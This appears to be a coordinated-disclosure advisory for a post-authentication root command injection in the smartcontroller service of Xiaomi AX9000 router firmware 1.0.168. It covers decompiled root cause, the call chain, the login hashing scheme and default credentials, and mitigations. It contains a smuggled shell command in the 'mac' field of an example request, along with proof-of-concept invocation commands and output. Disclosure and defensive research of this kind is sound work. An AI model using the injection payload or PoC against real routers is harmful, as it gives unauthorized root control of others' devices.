# Xiaomi Router AX9000 (RA70) — `smartcontroller` OS Command Injection

> **CVE ID:** pending assignment (coordinated disclosure)
> **Affected firmware:** Xiaomi Router AX9000 (RA70) `1.0.168` (confirmed)
> **Weakness:** CWE-78 — Improper Neutralization of Special Elements used in an OS Command
> **Severity:** CVSS 4.0 `8.7 High` (`CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N`); CVSS 3.1 `8.8 High` (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`)
> **Attack type:** Post-authentication remote code execution as `root`

This repository contains the technical description and proof of concept for an OS command injection in the `smartcontroller` service of Xiaomi AX9000 firmware `1.0.168`, distinct from [CVE-2023-26315](https://www.cve.org/CVERecord?id=CVE-2023-26315) (`plugincenter` / `PluginApi::getIdForVendor`).

---

## 1. Summary

`smartcontroller` (`/usr/sbin/smartcontroller`) builds an `/usr/sbin/sysapi macfilter set` shell command using `sprintf()` with the user-controlled `payload.mac` field of a smart-home scene action, without any validation, whitelist, or shell escaping. The resulting command is passed to `system()` and executed as `root`. Shell metacharacters in `payload.mac` therefore yield arbitrary root OS command execution.

The vulnerable ubus method `smartcontroller.process_request` is reachable from the authenticated Web management interface via `POST /cgi-bin/luci/;stok=<token>/api/xqsmarthome/request_smartcontroller`, which Base64-encodes the `payload` parameter and executes `thrifttunnel 2 <base64>`. `thrifttunnel` mode 2 forwards the decoded payload verbatim to `ubus_invoke_fd(..., "smartcontroller", "process_request", ...)`.

**Prerequisites:** network access to the router's Web management port and an authenticated administrator session (`stok`). This is **not** an unauthenticated RCE.

---

## 2. Affected sample

| Item          | Value                                                        |
| ------------- | ------------------------------------------------------------ |
| Firmware file | `miwifi_ra70_firmware_cc424_1.0.168.bin`                     |
| Size          | 44,696,516 bytes                                             |
| SHA256        | `43fdbc81e2ec6c90655433629db4b751ccd09164fe53d1d975db82f2fa354497` |
| ROM version   | `1.0.168`                                                    |
| Hardware      | `RA70` (Xiaomi Router AX9000)                                |
| Kernel        | Linux 4.4.16                                                 |
| Build time    | Mon, 30 Jan 2023 10:28:49 +0000                              |
| GTAG          | `5c0cebbe87d27f180319ca711a630fc1eb121e87`                   |
| Architecture  | ARM64 / AArch64, musl libc                                   |
| UBI offset    | `0x2B4` (692) after `HDR1` header                            |

Only version `1.0.168` was verified in this research; other versions are not asserted as affected or unaffected.

---

## 3. Root cause

Decompiled with IDA Pro 9.3 / Hex-Rays.

`sub_5D2C @ 0x5D2C` (`/usr/sbin/smartcontroller`):

```c
bool __fastcall sub_5D2C(const char *a1, char a2)
{
  ...
  if ( a2 ) v2 = "no"; else v2 = "yes";
  sprintf(s, "/usr/sbin/sysapi macfilter set mac=%s wan=%s;/usr/sbin/sysapi macfilter commit",
          a1, v2);
  return sub_6F28(s);
}
```

`sub_6F28 @ 0x6F28`:

```c
bool __fastcall sub_6F28(char *a1)
{
  if ( sub_6C5C((unsigned __int8 *)a1) ) return 0;  // NULL/empty check only
  sub_70B0(2, "system command: %s\n", a1);
  if ( system(a1) ) sub_70B0(2, "system call error\n");
  else return 1;
  return v3;
}
```

`sub_5F4C @ 0x5F4C` parses the scene action JSON and extracts `command` and `mac`; `sub_6380 @ 0x6380` is the action timer callback. No character whitelist or escaping is applied to `mac`.

In addition, `s` plus adjacent locals provide roughly 96 bytes of stack space while the fixed template is already 77 bytes, so an overly long `mac` also creates a stack buffer overflow risk.

---

## 4. Call chain

```text
POST /cgi-bin/luci/;stok=<token>/api/xqsmarthome/request_smartcontroller
  payload = {"command":"scene_setting", ..., "action_list":[
    {"thirdParty":"xmrouter", "type":"normal_test", "name":"pwn", "keyName":"pwn",
     "payload":"{\"command\":\"wan_block\",\"mac\":\";id>/tmp/PWN_SMART_HTTP;\"}",
     "delay":0, "block":false}]}
  |
  +-- LuCI /www/cgi-bin/luci (FastCGI 127.0.0.1:8920)
  |     +-- /usr/lib/lua/xiaoqiang/common/XQConfigs.lua
  |           THRIFT_TUNNEL_TO_SMARTHOME_CONTROLLER = "thrifttunnel 2 '%s'"
  |     +-- /usr/sbin/thrifttunnel 2 <base64(payload)>
  |           +-- ubus_invoke_fd(..., "smartcontroller", "process_request", ...)
  |                 +-- sub_6380 -> sub_5F4C (json_object_get_string "mac")
  |                       +-- sub_5D2C @ 0x5D2C -> sprintf() shell command
  |                             +-- sub_6F28 @ 0x6F28 -> system() -> /bin/sh (root)
  |
  +-- then: payload = {"command":"scene_start","id":<assigned_scene_id>}
        (starts the action timer that executes the injected command)
```

Observed `thrifttunnel` mode mapping:

| LuCI API                                   | mode | backend                                                  |
| ------------------------------------------ | ---- | -------------------------------------------------------- |
| `/api/xqdatacenter/request`                | `0`  | `datacenter` Thrift on `127.0.0.1:9090` (CVE-2023-26315) |
| `/api/xqsmarthome/request`                 | `1`  | —                                                        |
| `/api/xqsmarthome/request_smartcontroller` | `2`  | ubus `smartcontroller.process_request` (this issue)      |

---

## 5. Authentication

`/api/xqsystem/login` uses a SHA-1 nonce challenge-response with a hardcoded key present in the Web frontend:

```text
KEY      = "a2ffa5c9be07488bbb04a3a47d3c5f6a"
nonce    = "0__<unix_time>_<rand(0..9999)>"
pwd_hash = SHA1(nonce + SHA1(password + KEY))
POST /cgi-bin/luci/api/xqsystem/login
  username=admin&logtype=2&nonce=<nonce>&password=<pwd_hash>&init=0
-> {"url":"/cgi-bin/luci/;stok=<token>/web/home","token":"<token>","code":0}
```

Default credentials on the tested image are `admin` / `admin`. The `stok` value is then used in the `;stok=<token>/` path segment.

---

## 6. Proof of Concept

Two scripts are provided:

* `poc/poc_http.py` — standalone HTTP PoC against a running router Web management interface (or a working emulation HTTP frontend).
* `poc/poc_emulation_fcgi.py` — the exact FastCGI-based PoC used to validate the issue in the QEMU AArch64 user-mode + chroot emulation. It talks directly to the LuCI FastCGI backend on `127.0.0.1:8920` (used because the customized nginx `SO_ORIGINAL_DST` handling crashes under QEMU user-mode; this is equivalent at the HTTP API layer).

### Quick test (HTTP)

```bash
python3 poc/poc_http.py --target http://192.168.31.1 --password admin \
    --cmd 'id>/tmp/PWN_SMART_HTTP'
```

### Test in the emulated firmware (FastCGI)

```bash
# On the Kali host with the extracted SquashFS mounted at /home/kali/squashfs-root
python3 poc/poc_emulation_fcgi.py --root /home/kali/squashfs-root --port 8920
```

### Observed output (emulation)

```text
TOKEN: ecdd2750e0d2ebf4be5c1074f9a6cf00
=== scene_setting ===
{ "code": 0, "msg": "", "id": 30015 }
SCENE ID: 30015
=== scene_start ===
{ "code": 0, "msg": "" }
=== EVIDENCE (/tmp/PWN_SMART_HTTP) ===
uid=0(root) gid=0(root) groups=0(root)
```

> Note: `scene_setting` returns a server-assigned scene ID (e.g. `30015`) which must be passed to `scene_start`. In some configurations the SmartController subsystem must be active first; when it is not running the API returns `{"code":-100,"msg":"connect failed"}`.

---

## 7. Difference from CVE-2023-26315

|               | CVE-2023-26315 / CNVD-2024-23093                     | This issue                                                   |
| ------------- | ---------------------------------------------------- | ------------------------------------------------------------ |
| Binary        | `plugincenter` `PluginApi::getIdForVendor @ 0x8DA94` | `smartcontroller` `sub_5D2C @ 0x5D2C`                        |
| Web entry     | `/api/xqdatacenter/request` → `thrifttunnel 0`       | `/api/xqsmarthome/request_smartcontroller` → `thrifttunnel 2` |
| Tainted field | `payload.appid`                                      | `action_list[].payload.mac`                                  |
| Sink          | `CommonUtils::sCallSystem @ 0x9B760` → `popen()`     | `sub_6F28 @ 0x6F28` → `system()`                             |
| Root cause    | `IsValidAppId` failure missing `return`              | `sprintf` with unvalidated `mac`                             |

These are independent vulnerabilities in different binaries and should be tracked separately.

---

## 8. Mitigation

1. Replace `sprintf` in `sub_5D2C` with a bounds-checked `snprintf` using the actual buffer size.
2. Strictly validate `mac` against `^[0-9a-fA-F]{2}(:[0-9a-fA-F]{2}){5}$` and enforce a length limit.
3. Replace shell command construction with direct `execve` argument arrays so shell metacharacters are never interpreted.
4. Restrict callers of `smartcontroller.process_request` via ubus ACL and apply least privilege to supporting services.
5. Upgrade to the latest vendor firmware and do not expose the router Web management interface to the WAN.

---

## 9. Credits

*(Reporter name / handle to be filled in before publication.)*

## 10. Disclaimer

This material is provided for authorized firmware security research and defensive validation only. Do not use it against devices you do not own or have explicit permission to test.
